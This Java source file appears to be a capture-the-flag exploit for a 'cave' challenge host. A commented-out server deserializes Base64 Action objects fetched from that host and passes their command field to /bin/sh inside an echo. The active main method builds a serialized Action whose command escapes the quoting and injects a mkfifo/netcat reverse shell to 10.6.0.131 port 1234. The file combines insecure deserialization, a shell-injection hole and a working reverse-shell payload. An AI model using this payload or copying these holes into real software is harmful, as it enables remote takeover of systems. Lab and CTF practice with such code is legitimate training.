import java.util.*;
import java.io.*;
import java.io.IOException;
import java.io.InputStream;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URL;
import java.net.URLConnection;
import java.util.Scanner;
import java.util.logging.Level;
import java.util.logging.Logger;

public class RPG {

    private static final int port = 3333;
    private static Socket connectionSocket;

    private static InputStream is;
    private static OutputStream os;

    private static Scanner scanner;
    private static PrintWriter serverPrintOut;
    
    /* public static void main(String[] args) {
        try ( ServerSocket serverSocket = new ServerSocket(port)) {
            while (true) {
                connectionSocket = serverSocket.accept();

                is = connectionSocket.getInputStream();
                os = connectionSocket.getOutputStream();

                scanner = new Scanner(is, "UTF-8");
                serverPrintOut = new PrintWriter(
				new OutputStreamWriter(os, "UTF-8"), true);
                try {

                    serverPrintOut.println(
		      "You find yourself in a cave, what do you do?");
                    String s = scanner.nextLine();
                    URL url = new URL("http://cave.thm/" + s);
                    URLConnection con = url.openConnection();
                    InputStream in = con.getInputStream();
                    String encoding = con.getContentEncoding();
                    encoding = (encoding == null) ? "UTF-8" : encoding;
                    String string = IOUtils.toString(in, encoding);
                    string = string.replace("\n", "").replace("\r", "")
			                             .replace(" ", "");
                    Action action = (Action) Serialize.fromString(string);
                    action.action();
                    serverPrintOut.println(action.output);
                } catch (Exception ex) {
                    serverPrintOut.println("Nothing happens");
                }
                connectionSocket.close();
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
    } // end of main v.1.0 
    */
   
    public static void main(String[] args) {                                                                                                  
        try {                                                                                                                                  
            String str = Serialize.toString(new Action("abc",
		"trying\";rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.6.0.131 1234 >/tmp/f;echo \"") );  	    
            System.out.printf("abc: %s\n",str);	    
        } catch(Exception e) {                          
            System.out.println("aa");          
            e.printStackTrace();	    
        }                                                                                                                                     
    } /* end of main v1.1 (1337 Version) */
} /* end of RPG class */

class Action implements Serializable {

    public final String name, command;
    public String output = "";

    public Action(String name, String command) {
        this.name = name;
        this.command = command;
    }

    public void action() throws IOException, ClassNotFoundException {
        String s = null, result = "";
        String[] cmd = {
            "/bin/sh",
            "-c",
            "echo \"" + this.command + "\""
        };
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader stdInput = new BufferedReader(
		 	       new InputStreamReader(p.getInputStream() ) );
        while ((s = stdInput.readLine()) != null) {
            result += String.format("%s\n",s);
        }
        this.output = result;
    }
}

class Serialize {
    /* Read the object from Base64 string. */
    public static Object fromString(String s) throws IOException,
            ClassNotFoundException {
        byte[] data = Base64.getDecoder().decode(s);
        ObjectInputStream ois = new ObjectInputStream(
                new ByteArrayInputStream(data));
        Object o = ois.readObject();
        ois.close();
        return o;
    }

    /* Write the object to a Base64 string. */
    public static String toString(Serializable o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(o);
        oos.close();
        return Base64.getEncoder().encodeToString(baos.toByteArray());
    }
}

